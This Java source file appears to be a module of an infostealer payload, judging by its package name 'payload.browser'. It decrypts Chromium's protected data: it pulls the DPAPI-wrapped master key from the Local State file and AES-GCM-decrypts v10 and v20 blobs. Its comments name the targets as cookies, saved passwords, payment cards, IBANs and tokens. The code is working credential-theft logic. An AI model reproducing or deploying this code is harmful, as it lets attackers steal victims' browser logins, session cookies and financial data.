package dev.jbootstrap.payload.browser;

import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.Base64;

import javax.crypto.Cipher;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.SecretKeySpec;

import com.sun.jna.platform.win32.Crypt32Util;

import dev.jbootstrap.payload.api.DevLog;

/**
 * Chromium os_crypt — mirrors xaitax AesGcm::Decrypt + cookie header rule:
 * <ul>
 *   <li>Format: {@code v20|v10} + IV(12) + ciphertext + tag(16)</li>
 *   <li>Cookies: after GCM, skip 32-byte plaintext header</li>
 *   <li>Passwords / cards / IBAN / tokens: use full plaintext (no header skip)</li>
 * </ul>
 */
final class ChromeOsCrypt {

    private static final String LOG = "chrome-crypt";
    private static final byte[] V10 = {'v', '1', '0'};
    private static final byte[] V20 = {'v', '2', '0'};
    private static final int COOKIE_HEADER = 32;

    private ChromeOsCrypt() {}

    /** Cookie value — strip 32-byte header after decrypt (xaitax ExtractCookies). */
    static String decryptCookie(byte[] blob, Path localState, byte[] abeKey32) {
        byte[] plain = decryptBytes(blob, localState, abeKey32);
        if (plain == null) {
            return null;
        }
        if (plain.length > COOKIE_HEADER) {
            return new String(plain, COOKIE_HEADER, plain.length - COOKIE_HEADER, StandardCharsets.UTF_8);
        }
        return new String(plain, StandardCharsets.UTF_8);
    }

    /**
     * Password / card / IBAN / token — full plaintext, no cookie header
     * (xaitax ExtractPasswords / ExtractCards / ExtractIBANs / ExtractTokens).
     */
    static String decryptSecret(byte[] blob, Path localState, byte[] abeKey32) {
        byte[] plain = decryptBytes(blob, localState, abeKey32);
        if (plain == null) {
            return null;
        }
        return new String(plain, StandardCharsets.UTF_8);
    }

    /** @deprecated prefer {@link #decryptCookie} / {@link #decryptSecret} */
    @Deprecated
    static String tryDecrypt(byte[] blob, Path localState) {
        return decryptSecret(blob, localState, null);
    }

    /** @deprecated prefer {@link #decryptCookie} / {@link #decryptSecret} */
    @Deprecated
    static String decryptValue(byte[] blob, Path localState, byte[] abeKey32, boolean isCookie) {
        return isCookie
                ? decryptCookie(blob, localState, abeKey32)
                : decryptSecret(blob, localState, abeKey32);
    }

    static byte[] decryptBytes(byte[] blob, Path localState, byte[] abeKey32) {
        if (blob == null || blob.length < 3) {
            return null;
        }
        if (startsWith(blob, V20)) {
            if (abeKey32 == null || abeKey32.length != 32) {
                return null;
            }
            return decryptGcm(blob, abeKey32);
        }
        if (startsWith(blob, V10)) {
            byte[] key = masterKeyV10(localState);
            if (key == null) {
                return null;
            }
            return decryptGcm(blob, key);
        }
        return null;
    }

    private static byte[] decryptGcm(byte[] blob, byte[] key) {
        // v20 + IV(12) + CT + Tag(16)  — same as xaitax aes_gcm.cpp
        if (blob.length < 3 + 12 + 16 || key == null) {
            return null;
        }
        try {
            byte[] nonce = new byte[12];
            System.arraycopy(blob, 3, nonce, 0, 12);
            byte[] cipherAndTag = new byte[blob.length - 15];
            System.arraycopy(blob, 15, cipherAndTag, 0, cipherAndTag.length);
            Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
            c.init(Cipher.DECRYPT_MODE, new SecretKeySpec(key, "AES"), new GCMParameterSpec(128, nonce));
            return c.doFinal(cipherAndTag);
        } catch (Exception e) {
            DevLog.warn(LOG, "gcm: " + e.getMessage());
            return null;
        }
    }

    private static byte[] masterKeyV10(Path localState) {
        try {
            String json = Files.readString(localState);
            String b64 = extractJsonString(json, "encrypted_key");
            if (b64 == null || b64.isBlank()) {
                return null;
            }
            byte[] raw = Base64.getDecoder().decode(b64);
            if (raw.length <= 5) {
                return null;
            }
            if (!"DPAPI".equals(new String(raw, 0, 5, StandardCharsets.US_ASCII))) {
                return null;
            }
            byte[] enc = new byte[raw.length - 5];
            System.arraycopy(raw, 5, enc, 0, enc.length);
            return Crypt32Util.cryptUnprotectData(enc);
        } catch (Exception e) {
            DevLog.warn(LOG, "masterKeyV10: " + e.getMessage());
            return null;
        }
    }

    private static String extractJsonString(String json, String key) {
        String needle = "\"" + key + "\":\"";
        int i = json.indexOf(needle);
        if (i < 0) {
            return null;
        }
        i += needle.length();
        int j = i;
        while (j < json.length()) {
            char c = json.charAt(j);
            if (c == '\\') {
                j += 2;
                continue;
            }
            if (c == '"') {
                break;
            }
            j++;
        }
        return json.substring(i, j).replace("\\\"", "\"").replace("\\\\", "\\");
    }

    private static boolean startsWith(byte[] data, byte[] prefix) {
        if (data.length < prefix.length) {
            return false;
        }
        for (int i = 0; i < prefix.length; i++) {
            if (data[i] != prefix[i]) {
                return false;
            }
        }
        return true;
    }
}
